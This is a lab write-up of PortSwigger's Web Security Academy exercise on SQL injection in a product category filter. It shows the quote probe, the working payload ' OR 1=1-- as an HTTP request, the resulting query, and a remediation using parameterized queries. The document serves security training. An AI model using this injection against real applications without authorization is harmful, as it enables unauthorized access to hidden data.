# SQL Injection — Retrieval of Hidden Data

> **PortSwigger Web Security Academy** · Difficulty: Apprentice
> Lab: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data
> https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data

---

## 1. Summary

The category filter passes user input directly into a SQL query, allowing an attacker to bypass filters and retrieve unreleased products.

**Impact:** Unauthorized data disclosure
**Root cause:** Unsanitized input concatenated into a SQL query

---

## 2. Target & Scope

- **Application:** PortSwigger lab (sandboxed, authorized training environment)
- **Vulnerable endpoint:** `GET /filter?category=`
- **Parameter tested:** `category`
- **Tools:** Burp Suite Community Edition (Proxy, Repeater)

---

## 3. Methodology

### 3.1 Establish baseline
The category page shows a subset of products. The objective is to test whether additional products are hidden by a server-side filter.

<img width="1917" height="910" alt="Screenshot 2026-11-28 125147" src="https://github.com/user-attachments/assets/abf15787-c1a9-45e1-8b61-aaf0846e381a" />

*Normal category page*


### 3.2 Probe the input
I appended `'` after the filter value to test for quote breakout.

```
GET /filter?category=Accessories' HTTP/2
```

**Observation:** `500 Internal Server Error` — the appended quote broke the SQL syntax, confirming input reaches the query unsanitized.

<img width="1595" height="836" alt="Screenshot 2026-11-27 193527" src="https://github.com/user-attachments/assets/b3970a15-40ef-4c30-bcfc-d693e83d721f" />

*Repeater request and status code 500 Internal Server Error response*

### 3.3 Reason about the backend
The user input passes into the query directly between the string literals.

```sql
SELECT * FROM products WHERE category = '[input]' AND released = 1
```

### 3.4 Craft the exploit
The payload consists of `'`, `OR 1=1`, and `--`. The `'` breaks the input out of the string literal, `OR 1=1` is an always-true condition that makes the server return every row, and `--` comments out the trailing `AND released = 1`, making the server return both released and unreleased products.

```
GET /filter?category=Accessories'+OR+1=1-- HTTP/2
```

| Piece | Purpose |
|-------|---------|
| `'`   | Break out of the string literal |
| `OR 1=1` | Always-true condition → every row matches |
| `--`  | Comment out the trailing `AND released = 1` |

**Resulting query:**
```sql
SELECT * FROM products WHERE category = 'Accessories' OR 1=1--' AND released = 1
```

**Result:** `200 OK`, all products returned, including hidden/unreleased.

<img width="1595" height="837" alt="Screenshot 2026-11-27 193703" src="https://github.com/user-attachments/assets/c9cf177b-ba83-4cfb-8884-3080150d66e0" />

*Exploit request and expanded response*


<img width="1648" height="801" alt="Screenshot 2026-11-27 193940" src="https://github.com/user-attachments/assets/292c574c-7a9a-41cc-82d8-fec1bc067963" />

*Solved banner*

---

## 4. Root Cause Analysis

User input is concatenated directly into the SQL string, so the database parses it as **code rather than data**.

```python
# Vulnerable
query = "SELECT * FROM products WHERE category = '" + category + "' AND released = 1"
```

Because the input becomes part of the SQL text, an attacker can inject syntax (quotes, operators, comments) that changes the meaning of the query.

---

## 5. Remediation

```python
# Secure — parameterized query
query = "SELECT * FROM products WHERE category = %s AND released = 1"
db.execute(query, (category,))
```

**Why it works:** The query structure is compiled first; the input is bound as a pure value and can never alter the grammar. A payload like `' OR 1=1--` would be treated as a literal category name and simply match nothing.

**Defense in depth:**
- Least-privilege database account
- Allow-list known category values
- Generic error pages (don't leak DB details via stack traces)

---

## 6. Lessons Learned

The thing that confused me most at first was this: if I don't even know there's hidden data, why would I test for it? What made it click is that you're not really hunting for the hidden products. You're just checking how the app handles your input. The hidden rows only turn up afterwards, as a result. That changed the way I look at parameters now.

My first payload was actually wrong. I wrote ' OR 1=1'-- with an extra quote, because I thought I had to close every quote I open. It just gave me another 500. Then I realised the -- already comments out the query's own closing quote, so I don't need to add one myself. Small thing, but it took me a while to see it.

I also used to assume an error means I did something wrong. Here the 500 was the useful part — it told me my input was reaching the query. And a detailed error can even show which database is running, which would make the next step easier for an attacker.

Next time I look at a web app, I think I'll just test every input the same way instead of trying to guess where the bug is.

---

*Authorized testing conducted within PortSwigger's sandboxed lab environment.*
